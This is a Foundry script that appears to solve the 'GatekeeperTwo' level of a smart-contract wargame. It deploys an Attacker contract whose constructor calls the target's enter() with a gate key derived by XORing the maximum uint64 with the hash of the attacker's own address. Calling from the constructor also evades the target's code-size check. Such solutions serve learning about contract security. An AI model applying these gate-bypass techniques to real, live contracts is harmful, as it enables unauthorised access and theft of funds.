// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function enter(bytes8 _gateKey) external returns (bool);
}

contract Attacker {
    constructor(address _target) {
        ITarget target = ITarget(_target);

        uint64 hashed = uint64(
            bytes8(keccak256(abi.encodePacked(address(this))))
        );

        uint64 keyUint = type(uint64).max ^ hashed;
        bytes8 gateKey = bytes8(keyUint);
        bool ok = target.enter(gateKey);
        require(ok, "GatekeeperTwo::enter failed");
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        Attacker attacker = new Attacker(address(target));

        tearDownBase();
    }
}
